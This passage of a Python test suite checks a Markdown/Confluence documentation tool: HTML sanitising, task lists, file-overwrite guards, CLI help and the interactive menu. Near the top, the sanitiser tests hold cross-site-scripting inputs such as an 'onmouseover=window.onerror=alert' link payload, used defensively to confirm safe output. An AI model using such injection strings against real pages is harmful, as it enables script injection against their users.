            self.assertNotIn("<kbd", comp_m3.terms_payload["tip-1"]["desc"])
            self.assertIn("a onmouseover=1", comp_m3.terms_payload["tip-1"]["title"])
            self.assertIn("d k", comp_m3.terms_payload["tip-1"]["desc"])
            self.assertIn('<kbd class="dk-kbd">a</kbd>', body_m3)

            comp_n2 = doc_kit.markdown.MarkdownCompiler(base)
            _, body_n2 = comp_n2.compile("[docs](https://e.com/`a`/b)")
            self.assertIn('href="#"', body_n2)

            comp_m4 = doc_kit.markdown.MarkdownCompiler(base)
            _, body_m4 = comp_m4.compile("t ![alt](`a` x)")
            self.assertIn('<img src="#" alt="alt">', body_m4)

            comp_ok = doc_kit.markdown.MarkdownCompiler(base)
            _, body_ok = comp_ok.compile("[`code`](https://example.com)")
            self.assertIn('<a href="https://example.com"><code>code</code></a>', body_ok)

            cf_forged_nul_placeholder = doc_kit.confluence.markdown_to_confluence(
                "[a](u onmouseover=window.onerror=alert;throw+1 z) [b](\x00CF0\x00)"
            )
            self._assert_safe_html(cf_forged_nul_placeholder)


class TestTaskListRendering(unittest.TestCase):
    def test_mixed_ordered_and_nested_task_lists_preserve_all_items(self):
        with tempfile.TemporaryDirectory() as td:
            base = pathlib.Path(td)

            comp_mix = doc_kit.markdown.MarkdownCompiler(base)
            _, html_mix = comp_mix.compile("- [ ] task one\n- plain item\n- [x] task two\n")
            self.assertIn('<ul data-checklist="cl-1">', html_mix)
            self.assertIn('data-chk="cl-1-0"', html_mix)
            self.assertIn('data-chk="cl-1-1" checked', html_mix)
            self.assertIn("<li>plain item</li>", html_mix)
            self.assertLess(html_mix.index("task one"), html_mix.index("plain item"))
            self.assertLess(html_mix.index("plain item"), html_mix.index("task two"), "a mixed list keeps every item in source order")

            comp_pure = doc_kit.markdown.MarkdownCompiler(base)
            _, html_pure = comp_pure.compile("- [ ] first\n- [x] second\n")
            self.assertIn('<div class="dk-check-wrap" data-checklist="cl-1">', html_pure, "a pure checklist keeps its progress wrapper")
            self.assertIn('<input type="checkbox" data-chk="cl-1-0">', html_pure)
            self.assertIn('<input type="checkbox" data-chk="cl-1-1" checked>', html_pure)

            comp_nest = doc_kit.markdown.MarkdownCompiler(base)
            _, html_nest = comp_nest.compile("- [ ] parent\n  - [x] child\n")
            self.assertIn('<input type="checkbox" data-chk="cl-1-0">', html_nest)
            self.assertIn("</label><ul>", html_nest, "a nested task's checkbox is outside the parent's <label>")
            self.assertIn(
                '<li class="dk-task-li"><label class="dk-check-item"><input type="checkbox" checked><span>child</span></label></li>',
                html_nest,
            )
            self.assertNotIn('data-chk="cl-1-1"', html_nest, "only top-level tasks are persisted")

            comp_ol = doc_kit.markdown.MarkdownCompiler(base)
            _, html_ol = comp_ol.compile("1. [ ] step one\n2. plain step\n3. [x] step three\n")
            self.assertIn('<ol data-checklist="cl-1">', html_ol, "an ordered task list keeps its numbering container")
            self.assertIn('data-chk="cl-1-0"', html_ol)
            self.assertIn('data-chk="cl-1-1" checked', html_ol)
            self.assertIn("<li>plain step</li>", html_ol)


class TestCliOutputGuards(unittest.TestCase):
    def test_confluence_to_markdown_never_overwrites_markdown(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            src = p / "page.html"
            src.write_text("<h1>Imported</h1><p>Body</p>", encoding="utf-8")
            existing = p / "page.md"
            existing.write_text("# Original Markdown\n", encoding="utf-8")

            r = run_cli("confluence", str(src))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("page-2.md", r.stdout, "page.md exists, so the Markdown goes to page-2.md and the run says so")
            self.assertEqual(existing.read_text(encoding="utf-8"), "# Original Markdown\n")
            self.assertIn("# Imported", (p / "page-2.md").read_text(encoding="utf-8"))
            r = run_cli("confluence", str(src), "-o", str(existing))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("page-3.md", r.stdout)
            self.assertEqual(existing.read_text(encoding="utf-8"), "# Original Markdown\n")

            guide = p / "guide.md"
            guide.write_text("# Guide\n\nBody.\n", encoding="utf-8")
            self.assertEqual(run_cli("confluence", str(guide)).returncode, 0)
            self.assertTrue((p / "guide.confluence.xml").is_file())
            r = run_cli("confluence", str(p / "guide.confluence.xml"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertTrue((p / "guide-2.md").is_file(), "exported XML comes back as guide.md, not guide.confluence.md")
            self.assertEqual(guide.read_text(encoding="utf-8"), "# Guide\n\nBody.\n")

    def test_input_overwrite_protection_across_aliases_symlinks_hardlinks_and_commands(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            src = p / "same.md"
            orig = "# Keep Source\n\nBody text.\n"
            src.write_text(orig, encoding="utf-8")

            r1 = run_cli("html", str(src), "-o", str(src))
            self.assertNotEqual(r1.returncode, 0)
            self.assertEqual(src.read_text(encoding="utf-8"), orig)

            upper_case_alias = p / "SAME.md"
            on_a_case_insensitive_file_system = upper_case_alias.exists() and os.path.samefile(src, upper_case_alias)
            if on_a_case_insensitive_file_system:
                r_case = run_cli("html", str(src), "-o", str(upper_case_alias))
                self.assertNotEqual(r_case.returncode, 0)
                self.assertEqual(src.read_text(encoding="utf-8"), orig)

            sym = p / "alias.html"
            sym.symlink_to(src)
            r_sym = run_cli("html", str(src), "-o", str(sym))
            self.assertNotEqual(r_sym.returncode, 0)
            self.assertEqual(src.read_text(encoding="utf-8"), orig)

            hl = p / "hl-out.html"
            os.link(src, hl)
            r_hl = run_cli("html", str(src), "-o", str(hl))
            self.assertNotEqual(r_hl.returncode, 0)
            self.assertEqual(src.read_text(encoding="utf-8"), orig)

            other_md = p / "other.md"
            other_md.write_text("# Other\n", encoding="utf-8")
            r_other = run_cli("html", str(src), "-o", str(other_md))
            self.assertNotEqual(r_other.returncode, 0, "HTML is never written into an existing .md path")
            self.assertEqual(other_md.read_text(encoding="utf-8"), "# Other\n")
            self.assertNotEqual(run_cli("html", str(src), "-o", str(p / "new.md")).returncode, 0, "nor into a new .md path")
            self.assertFalse((p / "new.md").exists())

            self.assertNotEqual(run_cli("confluence", str(src), "-o", str(src)).returncode, 0)
            self.assertEqual(src.read_text(encoding="utf-8"), orig)

            frag = p / "body.html"
            frag.write_text("<h1>Frag</h1><p>ok</p>", encoding="utf-8")
            self.assertNotEqual(run_cli("html", str(frag), "-o", str(frag)).returncode, 0)
            self.assertEqual(frag.read_text(encoding="utf-8"), "<h1>Frag</h1><p>ok</p>")

            fake_pdf = p / "doc.pdf"
            fake_pdf.write_bytes(b"%PDF-1.4\n")
            self.assertNotEqual(run_cli("pdf", str(fake_pdf)).returncode, 0)
            self.assertEqual(fake_pdf.read_bytes(), b"%PDF-1.4\n")

    def test_trailing_slash_creates_directory_and_book_collisions_and_multi_dir_guard(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            a = p / "a.md"
            a.write_text("# Page A\n\nContent.\n", encoding="utf-8")

            out_dir_str = str(p / "newdir") + "/"
            r = run_cli("html", str(a), "-o", out_dir_str)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertTrue((p / "newdir").is_dir())
            self.assertTrue((p / "newdir" / "a.html").is_file(), "a trailing slash makes a new directory for the page")

            clash_dir = p / "clash" / "a.html"
            clash_dir.mkdir(parents=True)
            r_clash = run_cli("html", str(a), "-o", str(p / "clash") + "/")
            self.assertNotEqual(r_clash.returncode, 0)
            self.assertIn("existing directory", r_clash.stderr)

            b1 = p / "b1"
            b2 = p / "b2"
            b1.mkdir()
            b2.mkdir()
            (b1 / "README.md").write_text("# One\n", encoding="utf-8")
            (b2 / "index.md").write_text("# Two\n", encoding="utf-8")
            (b2 / "README.md").write_text("# Three\n", encoding="utf-8")
            book_out = p / "bookout"
            r_col = run_cli("html", str(b1 / "README.md"), str(b2 / "index.md"), str(b2 / "README.md"), "-o", str(book_out))
            self.assertNotEqual(r_col.returncode, 0)
            self.assertIn("collision", r_col.stderr, "README.md and index.md both become index.html")
            self.assertFalse(book_out.exists(), "no output dir/files should be created on collision")

            nfc_file = b1 / (unicodedata.normalize("NFC", "ガイド") + ".md")
            nfd_file = b2 / (unicodedata.normalize("NFD", "ガイド") + ".md")
            nfc_file.write_text("# NFC\n", encoding="utf-8")
            nfd_file.write_text("# NFD\n", encoding="utf-8")
            r_norm = run_cli("html", str(nfc_file), str(nfd_file), "-o", str(p / "normout"))
            self.assertNotEqual(r_norm.returncode, 0)
            self.assertIn("collision", r_norm.stderr, "NFC and NFD spellings of one name collide across directories")
            self.assertFalse((p / "normout").exists())

            ch1 = b1 / "ch1.md"
            ch2 = b2 / "ch2.md"
            ch1.write_text("# Ch1\n\nSee [Ch2](ch2.md).\n", encoding="utf-8")
            ch2.write_text("# Ch2\n\nBack to [Ch1](ch1.md).\n", encoding="utf-8")
            r_no_o = run_cli("html", str(ch1), str(ch2))
            self.assertNotEqual(r_no_o.returncode, 0)
            self.assertIn("-o DIR", r_no_o.stderr, "a book from several directories needs -o")
            self.assertFalse((b1 / "ch1.html").exists())
            self.assertFalse((b1 / "dist").exists())
            self.assertFalse((b2 / "dist").exists())

            r_book = run_cli("html", str(ch1), str(ch2), "-o", str(p / "single-book"))
            self.assertEqual(r_book.returncode, 0, r_book.stderr)
            self.assertTrue((p / "single-book" / "ch1.html").is_file())
            self.assertTrue((p / "single-book" / "ch2.html").is_file())
            self.assertIn('href="ch2.html"', (p / "single-book" / "ch1.html").read_text(encoding="utf-8"))
            self.assertIn('href="ch1.html"', (p / "single-book" / "ch2.html").read_text(encoding="utf-8"))


class TestFriendlyCli(unittest.TestCase):
    USER_COMMANDS = {"html", "pdf", "confluence", "check", "new", "studio", "preview"}
    MAINTAINER_COMMANDS = {"playground", "minify", "bench"}

    @staticmethod
    def _run(*args: str, cwd=None, env=None) -> subprocess.CompletedProcess:
        environment_without_locale = {k: v for k, v in os.environ.items() if k not in ("LC_ALL", "LC_MESSAGES", "LANG")}
        no_terminal = subprocess.DEVNULL
        return subprocess.run(
            [sys.executable, str(DOCKIT_BIN), *args],
            cwd=str(cwd or REPO),
            capture_output=True,
            text=True,
            stdin=no_terminal,
            env={**environment_without_locale, **(env or {})},
        )

    def test_user_cli_has_only_these_commands_and_no_flag_but_out(self):
        parser = doc_kit.cli.build_parser()
        sub = next(a for a in parser._actions if isinstance(a, argparse._SubParsersAction))
        shown = {a.dest for a in sub._choices_actions}
        self.assertEqual(shown, self.USER_COMMANDS, "a new command needs a place in the menu and the README first")
        self.assertEqual(set(sub.choices), self.USER_COMMANDS | self.MAINTAINER_COMMANDS)
        top = {o for a in parser._actions for o in a.option_strings}
        self.assertEqual(top, {"-h", "--help", "-V", "--version"})
        for name, sp in sub.choices.items():
            opts = {o for a in sp._actions for o in a.option_strings}
            self.assertLessEqual(
                opts, {"-h", "--help", "-o", "--out"}, f"dockit {name}: prefer a safe default or an interactive question to a flag"
            )
        helptext = parser.format_help()
        for name in self.USER_COMMANDS:
            self.assertIn(name, helptext)
        for name in self.MAINTAINER_COMMANDS:
            self.assertNotIn(name, helptext, "maintainer commands stay out of --help")
        usage = doc_kit.cli.SHORT_USAGE
        self.assertTrue(5 <= len(usage.strip().splitlines()) <= 8, usage)
        for name in self.USER_COMMANDS:
            self.assertIn(f"dockit {name}", usage)
        for name in self.MAINTAINER_COMMANDS:
            self.assertNotIn(name, usage)

    def test_help_says_what_each_exit_code_means(self):
        epilog = " ".join(doc_kit.cli.build_parser().epilog.split())
        listed = epilog[epilog.index("Exit codes: ") + len("Exit codes: ") :]
        meaning = dict(re.findall(r"(\d+) ([^,]+?)(?:,|\.(?: |$))", listed))
        self.assertEqual(set(meaning), {"0", "1", "2", "130"}, listed)
        with tempfile.TemporaryDirectory() as td:
            missing = run_cli("html", str(pathlib.Path(td) / "missing.md"))
        self.assertEqual(missing.returncode, 1, missing.stderr)
        self.assertIn("error", meaning["1"], "a missing file exits 1 too, not only a failed check")
        self.assertEqual(run_cli("frobnicate").returncode, 2)
        self.assertIn("usage", meaning["2"])
        self.assertIn("studio or preview", meaning["0"], "Ctrl+C is how studio and preview stop: they exit 0, not 130")

    def test_the_skill_and_the_syntax_guides_name_every_directive_the_compiler_knows(self):
        for doc in ("skills/doc-kit/SKILL.md", "docs/syntax.en.md", "docs/syntax.md"):
            named = set(re.findall(r":::([a-z]+)", (REPO / doc).read_text(encoding="utf-8")))
            self.assertEqual(sorted(doc_kit.markdown.KNOWN_DIRECTIVES - named), [], f"{doc} does not show these directives")

    def test_no_document_gives_cards_an_argument_the_compilers_do_not_read_issue_122(self):
        documents = ["README.md", "README.ja.md", "skills/doc-kit/SKILL.md", "src/sample.md", "docs/syntax.en.md", "docs/syntax.md"]
        documents += [p.relative_to(REPO).as_posix() for p in sorted(REPO.glob("showcase/*.md"))]
        arguments_the_cards_read = {"2"}
        unread = [
            f"{doc}: :::cards {args}"
            for doc in documents
            for args in re.findall(r":::cards[ \t]+([^`|\n]*)", (REPO / doc).read_text(encoding="utf-8"))
            if set(args.strip("[]").split()) - arguments_the_cards_read
        ]
        self.assertEqual(unread, [], "filter chips come from two or more different [Tag]s, not from an argument")

    def _markdown_examples_of_the_syntax_guides(self):
        for doc in ("docs/syntax.en.md", "docs/syntax.md"):
            text = (REPO / doc).read_text(encoding="utf-8")
            examples = list(re.finditer(r"^```markdown\n([\s\S]*?)^```$", text, re.M))
            self.assertGreaterEqual(len(examples), 9, doc)
            yield from ((f"{doc}:{text.count(chr(10), 0, example.start()) + 1}", example.group(1)) for example in examples)

    def test_every_markdown_example_in_the_syntax_guides_passes_the_page_check_when_pasted_alone_issue_122(self):
        failed = []
        with tempfile.TemporaryDirectory() as td:
            for n, (where, example) in enumerate(self._markdown_examples_of_the_syntax_guides()):
                src = pathlib.Path(td) / f"example-{n}.md"
                src.write_text(example, encoding="utf-8")
                r = run_cli("html", str(src), "-o", str(src.with_suffix(".html")))
                failed.extend([f"{where}: {r.stderr.strip()}"] if r.returncode else [])
        self.assertEqual(failed, [], "a reader who pastes this example gets a page that fails the check")

    def test_docs_name_every_user_command_and_no_removed_one(self):
        for doc in ("README.md", "README.ja.md", "skills/doc-kit/SKILL.md"):
            text = (REPO / doc).read_text(encoding="utf-8")
            for name in sorted(self.USER_COMMANDS):
                self.assertIn(f"dockit {name}", text, f"{doc} must show `dockit {name}`")
        removed_cmd = re.compile(r"\bdockit (?:init|build|wrap|export|import|doctor|dev)\b")
        removed_flag = re.compile(
            r"\bdockit\b[^\n|;&#]*?\s(--force|-f|--no-check|--no-toc|--quiet|-q|--ja|--to|--port|--no-open|--template|--iterations|-n)(?![\w-])"
        )
        listed = subprocess.run(["git", "ls-files"], cwd=str(REPO), capture_output=True, text=True)
        if listed.returncode != 0:
            self.skipTest("not a git checkout")
        found = [
            f"{rel}:{n}: {line.strip()}"
            for rel in listed.stdout.splitlines()
            if not keeps_history_of_or_proves_removal_of_old_spellings(rel)
            for n, line in enumerate(read_text_or_empty_if_unreadable(REPO / rel).splitlines(), 1)
            if removed_cmd.search(line) or removed_flag.search(line)
        ]
        self.assertEqual(found, [], "a removed command or flag is still named")

    def test_without_a_terminal_dockit_never_prompts(self):
        with tempfile.TemporaryDirectory() as td:
            r = self._run(cwd=td)
            self.assertEqual(r.returncode, 2)
            self.assertEqual(r.stdout, "")
            self.assertEqual(r.stderr.strip(), doc_kit.cli.SHORT_USAGE.strip())
            for cmd in ("html", "pdf", "confluence", "check", "preview"):
                self._assert_a_command_without_its_file_fails_with_one_line_instead_of_prompting(cmd, td)
            r = self._run("frobnicate", cwd=td)
            self.assertEqual(r.returncode, 2)
            self.assertIn("frobnicate", r.stderr)
            for name in self.MAINTAINER_COMMANDS:
                self.assertNotIn(name, r.stderr)

    def _assert_a_command_without_its_file_fails_with_one_line_instead_of_prompting(self, cmd: str, td: str):
        with self.subTest(cmd=cmd):
            r = self._run(cmd, cwd=td)
            self.assertEqual(r.returncode, 2, r.stderr)
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
            self.assertTrue(r.stderr.startswith(f"dockit {cmd}:"), r.stderr)

    def test_a_bare_path_makes_html_next_to_it(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "guide.md").write_text("# Guide\n\n## One\n\nA.\n\n## Two\n\nB.\n", encoding="utf-8")
            r = self._run("guide.md", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(len(r.stdout.strip().splitlines()), 1, r.stdout)
            self.assertIn('class="dk-toc"', (p / "guide.html").read_text(encoding="utf-8"))
            self.assertFalse((p / "dist").exists(), "the page goes next to its source, not into dist/")
            book = p / "book"
            book.mkdir()
            (book / "README.md").write_text("# Book\n\n[One](one.md)\n", encoding="utf-8")
            (book / "one.md").write_text("# One\n\nText.\n", encoding="utf-8")
            r = self._run("html", "book", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(len(r.stdout.strip().splitlines()), 2, r.stdout)
            self.assertIn(
                'href="one.html"',
                (book / "index.html").read_text(encoding="utf-8"),
                "a folder becomes a book, each page next to its source",
            )
            self.assertIn("dk-book", (book / "one.html").read_text(encoding="utf-8"))
            r = self._run("nope.md", cwd=p)
            self.assertEqual(r.returncode, 1)
            self.assertIn("file not found", r.stderr)

    def test_new_never_overwrites_and_follows_the_locale(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            r = self._run("new", cwd=p, env={"LANG": "ja_JP.UTF-8"})
            self.assertEqual(r.returncode, 0, r.stderr)
            first = (p / "doc.md").read_text(encoding="utf-8")
            self.assertIn("このページでわかること", first)
            r = self._run("new", cwd=p, env={"LC_ALL": "en_US.UTF-8", "LANG": "ja_JP.UTF-8"})
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("doc-2.md", r.stdout)
            self.assertIn("Key takeaways", (p / "doc-2.md").read_text(encoding="utf-8"))
            self.assertEqual((p / "doc.md").read_text(encoding="utf-8"), first)
            r = self._run("new", "guide", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertTrue((p / "guide.md").is_file(), "a name without an extension becomes a .md file")
            self.assertEqual(self._run("html", "guide.md", cwd=p).returncode, 0)

    def test_confluence_direction_follows_the_input(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "guide.md").write_text("# Guide\n\n:::warn Careful\nMind the gap.\n:::\n", encoding="utf-8")
            r = self._run("confluence", "guide.md", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn('ac:name="warning"', (p / "guide.confluence.xml").read_text(encoding="utf-8"))
            r = self._run("confluence", "guide.confluence.xml", "-o", "back.md", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn(":::warn", (p / "back.md").read_text(encoding="utf-8"))
            r = self._run("confluence", "guide.md", "-o", "out.md", cwd=p)
            self.assertNotEqual(r.returncode, 0)
            self.assertFalse((p / "out.md").exists(), "Confluence XML is never written into a .md file")
            (p / "notes.txt").write_text("x\n", encoding="utf-8")
            r = self._run("confluence", "notes.txt", cwd=p)
            self.assertEqual(r.returncode, 2)
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)

    def test_check_reads_markdown_as_readability_and_html_as_the_page_check(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "guide.md").write_text("# Guide\n\nShort and clear.\n", encoding="utf-8")
            self.assertEqual(self._run("html", "guide.md", cwd=p).returncode, 0)
            r = self._run("check", "guide.md", "guide.html", cwd=p)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("Readability Score", r.stdout)
            self.assertIn("ok (1 page", r.stdout)
            (p / "bad.html").write_text('<!doctype html><html><body><p style="color:red">x</p></body></html>', encoding="utf-8")
            r = self._run("check", "bad.html", cwd=p)
            self.assertEqual(r.returncode, 1)
            self.assertIn("bad.html", r.stderr)

    def test_servers_take_the_next_free_port_and_open_no_browser_without_a_terminal(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "a.md").write_text("# A\n", encoding="utf-8")
            self._assert_the_studio_server_skips_a_busy_port(p)
            marker = p / "browser-opened"
            fake = p / "fake-browser"
            fake.write_text(f"#!/bin/sh\ntouch '{marker}'\n", encoding="utf-8")
            fake.chmod(0o755)
            for cmd in (["studio", str(p)], ["preview", str(p / "a.md")]):
                self._assert_without_a_terminal_the_server_prints_its_url_and_opens_nothing(cmd, fake, marker)

    def _assert_the_studio_server_skips_a_busy_port(self, root: pathlib.Path):
        with socket.socket() as taken:
            taken.bind(("127.0.0.1", 0))
            taken.listen(1)
            busy = taken.getsockname()[1]
            server, _token = doc_kit.studio.serve_on_free_port(lambda port: doc_kit.studio.make_studio_server(root, port=port), busy)
            try:
                self.assertNotEqual(server.server_address[1], busy)
            finally:
                server.server_close()

    def _assert_without_a_terminal_the_server_prints_its_url_and_opens_nothing(self, cmd, fake: pathlib.Path, marker: pathlib.Path):
        with self.subTest(cmd=cmd[0]):
            base = {k: v for k, v in os.environ.items() if k != "BROWSER"}
            proc = subprocess.Popen(
                [sys.executable, str(DOCKIT_BIN), *cmd],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                env={**base, "DOCKIT_BROWSER": str(fake), "BROWSER": str(fake)},
            )
            try:
                seen = read_lines_until_the_url_after_at_most_a_rebuilt_line(proc.stdout)
                self.assertRegex(seen, r"http://127\.0\.0\.1:\d+")
                time.sleep(0.3)
                self.assertFalse(marker.exists(), "no terminal: print the URL, open nothing")
            finally:
                proc.terminate()
                proc.wait(timeout=5)
                proc.stdout.close()


class TestInteractiveMenu(unittest.TestCase):
    @staticmethod
    def _menu(td: pathlib.Path, typed: str, lang: str = "ja"):
        typed_input, menu_output, output_of_started_commands, opened = io.StringIO(typed), io.StringIO(), io.StringIO(), []
        with contextlib.redirect_stdout(output_of_started_commands), contextlib.redirect_stderr(output_of_started_commands):
            rc = doc_kit.interactive.run_menu(typed_input, menu_output, doc_kit.cli.dispatch, cwd=td, lang=lang, open_file=opened.append)
        return rc, menu_output.getvalue(), output_of_started_commands.getvalue(), opened

    def test_menu_makes_html_of_the_newest_file_and_offers_to_open_it(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td).resolve()
            (p / "old.md").write_text("# Old\n", encoding="utf-8")
            os.utime(p / "old.md", (1, 1))
            (p / "new.md").write_text("# New\n", encoding="utf-8")
            rc, shown, _, opened = self._menu(p, "2\n1\n\n0\n")
            self.assertEqual(rc, 0)
            for item in ("Studio を開く", "HTML にする", "PDF にする", "Confluence と変換する", "新しい文書を作る", "文章をチェックする"):
                self.assertIn(item, shown)
            self.assertLess(shown.index("1) new.md"), shown.index("2) old.md"), "newest first")
            self.assertTrue((p / "new.html").is_file())
            self.assertFalse((p / "old.html").exists())
            self.assertEqual(opened, [p / "new.html"], "Enter means yes: open the page")
            rc, shown, _, opened = self._menu(p, "2\n2\nn\nq\n", lang="en")
            self.assertIn("Make HTML", shown)
            self.assertTrue((p / "old.html").is_file())
            self.assertEqual(opened, [])

    def test_bad_input_is_asked_again_and_end_of_input_quits(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td).resolve()
            (p / "a.md").write_text("# A\n", encoding="utf-8")
            rc, shown, _, _ = self._menu(p, "9\nabc\n2\n7\nzzz.md\nnotes.txt\n\n\n")
            self.assertEqual(rc, 0)
            self.assertGreaterEqual(shown.count("もう一度"), 2, shown)
            self.assertFalse((p / "a.html").exists())
            exit_codes_after_ctrl_d = [self._menu(p, typed)[0] for typed in ("", "2\n", "2\np\n", "5\n")]
            self.assertEqual(exit_codes_after_ctrl_d, [0, 0, 0, 0], "Ctrl-D anywhere quits cleanly")
            full_width_digits_from_a_japanese_ime = "２\n１\nn\n0\n"
            self.assertEqual(self._menu(p, full_width_digits_from_a_japanese_ime)[0], 0)
            self.assertTrue((p / "a.html").is_file())

    def test_picker_takes_a_typed_or_dragged_path_and_shows_at_most_twenty(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td).resolve()
            for i in range(25):
                (p / f"f{i:02d}.md").write_text(f"# F{i}\n", encoding="utf-8")
            sub = p / "my docs"
            sub.mkdir()
            (sub / "deep.md").write_text("# Deep\n", encoding="utf-8")
            rc, shown, _, _ = self._menu(
                p, f"2\np\n{sub / 'nope.md'}\n'{sub / 'deep.md'}'\nn\n2\n{str(sub / 'deep.md').replace(' ', chr(92) + ' ')}\nn\n0\n"
            )
            self.assertEqual(rc, 0)
            self.assertIn("20) ", shown)
            self.assertNotIn("21) ", shown)
            self.assertIn("見つかりません", shown)
            self.assertTrue((sub / "deep.html").is_file())

    def test_menu_converts_confluence_starts_a_document_and_checks(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td).resolve()
            rc, _, printed, _ = self._menu(p, "5\n\n5\nmemo\n0\n", lang="en")
            self.assertEqual(rc, 0)
            self.assertTrue((p / "doc.md").is_file())
            self.assertTrue((p / "memo.md").is_file())
            os.utime(p / "memo.md", (1, 1))
            rc, _, printed, _ = self._menu(p, "4\n1\n6\n1\n0\n")
            self.assertTrue((p / "doc.confluence.xml").is_file())
            self.assertIn("Readability Score", printed)
            rc, _, printed, _ = self._menu(p, "4\n1\n0\n")
            self.assertTrue((p / "doc-2.md").is_file(), "the newest file is now the XML: it goes back to Markdown, never over doc.md")

    def test_results_speak_the_menu_language_at_a_terminal_and_stay_plain_for_scripts(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td).resolve()
            (p / "guide.md").write_text("# Guide\n\nHello.\n", encoding="utf-8")
            r = TestFriendlyCli._run("html", "guide.md", cwd=p)
            self.assertRegex(r.stdout, r"^built \S*guide\.html \([0-9.]+ KB\) in [0-9.]+ms\n$", "scripts may parse this line")
            r = TestFriendlyCli._run("confluence", "guide.md", cwd=p)
            self.assertTrue(r.stdout.startswith("wrote Confluence Storage Format "), r.stdout)
            cases = [
                (lang, done, argv, name)
                for lang, done in (("ja_JP.UTF-8", "できました: "), ("en_US.UTF-8", "Done: "))
                for argv, name in (
                    (["html", str(p / "guide.md")], "guide.html"),
                    (["confluence", str(p / "guide.md")], "guide.confluence.xml"),
                    (["new", str(p / "n.md")], "n"),
                )
            ]
            for lang, done, argv, name in cases:
                self._assert_a_terminal_result_names_the_file_in_the_menu_language(lang, done, argv, name, p)

    def _dispatch_at_a_terminal(self, argv, lang: str) -> str:
        out = io.StringIO()
        with (
            unittest.mock.patch.dict(os.environ, {"LC_ALL": lang}),
            unittest.mock.patch.object(doc_kit.interactive, "is_interactive", return_value=True),
            contextlib.redirect_stdout(out),
        ):
            self.assertEqual(doc_kit.cli.dispatch(argv), 0)
        return out.getvalue()

    def _assert_a_terminal_result_names_the_file_in_the_menu_language(self, lang, done, argv, name, folder: pathlib.Path):
        with self.subTest(lang=lang, cmd=argv[0]):
            printed = self._dispatch_at_a_terminal(argv, lang)
            self.assertTrue(printed.startswith(done + name), printed)
            self.assertNotIn(str(folder), printed, "a person sees the file name, not the full path")

    def test_locale_picks_the_language(self):
        lang = doc_kit.interactive.ui_lang
        self.assertEqual(lang({"LANG": "ja_JP.UTF-8"}), "ja")
        self.assertEqual(lang({"LC_ALL": "en_US.UTF-8", "LANG": "ja_JP.UTF-8"}), "en")
        self.assertEqual(lang({"LC_MESSAGES": "ja_JP", "LANG": "C"}), "ja")
        self.assertEqual(lang({}), "en")

    @unittest.skipIf(os.name == "nt", "pseudo-terminals are POSIX only")
    def test_dockit_in_a_real_terminal_makes_html_from_the_menu(self):
        with tempfile.TemporaryDirectory() as td:
            (pathlib.Path(td) / "guide.md").write_text("# Guide\n\nHello.\n", encoding="utf-8")
            self._make_html_from_the_menu_in_a_terminal(td)
            self.assertIn("<title>Guide</title>", (pathlib.Path(td) / "guide.html").read_text(encoding="utf-8"))
            self._assert_a_command_without_its_file_asks_with_the_picker_and_ctrl_c_ends_with_130_and_no_traceback(td)

    @staticmethod
    def _spawn_in_a_terminal(args, cwd):
        import pty

        master, slave = pty.openpty()
        env = {k: v for k, v in os.environ.items() if k not in ("CI", "LC_ALL", "LC_MESSAGES", "NO_COLOR")}
        env.update(LANG="ja_JP.UTF-8", BROWSER="true", DOCKIT_BROWSER="true")
        proc = subprocess.Popen([sys.executable, str(DOCKIT_BIN), *args], cwd=cwd, stdin=slave, stdout=slave, stderr=slave, env=env)
        os.close(slave)
        return proc, master

    def _expect_on_the_terminal(self, master, seen: bytearray, text: str) -> str:
        deadline = time.monotonic() + 10
        while text.encode("utf-8") not in seen:
            left = deadline - time.monotonic()
            if left <= 0:
                self.fail(f"never saw {text!r} in:\n{seen.decode('utf-8', 'replace')}")
            chunk = read_terminal_output_ready_within(master, left)
            if chunk is None:
                continue
            if not chunk:
                self.fail(f"terminal closed before {text!r}:\n{seen.decode('utf-8', 'replace')}")
            seen.extend(chunk)
        return seen.decode("utf-8", "replace")

    def _make_html_from_the_menu_in_a_terminal(self, td: str):
        proc, master = self._spawn_in_a_terminal([], td)
        try:
            seen = bytearray()
            self._expect_on_the_terminal(master, seen, "HTML にする")
            os.write(master, b"2\n")
            self._expect_on_the_terminal(master, seen, "1) guide.md")
            os.write(master, b"1\n")
            self._expect_on_the_terminal(master, seen, "できました: guide.html（")
            self._expect_on_the_terminal(master, seen, "[Y/n]")
            os.write(master, b"n\n")
            del seen[:]
            self._expect_on_the_terminal(master, seen, "0) ")
            os.write(master, b"0\n")
            self.assertEqual(proc.wait(timeout=10), 0)
        finally:
            os.close(master)

    def _assert_a_command_without_its_file_asks_with_the_picker_and_ctrl_c_ends_with_130_and_no_traceback(self, td: str):
        proc, master = self._spawn_in_a_terminal(["pdf"], td)
        try:
            seen = bytearray()
            self._expect_on_the_terminal(master, seen, ") guide.md")
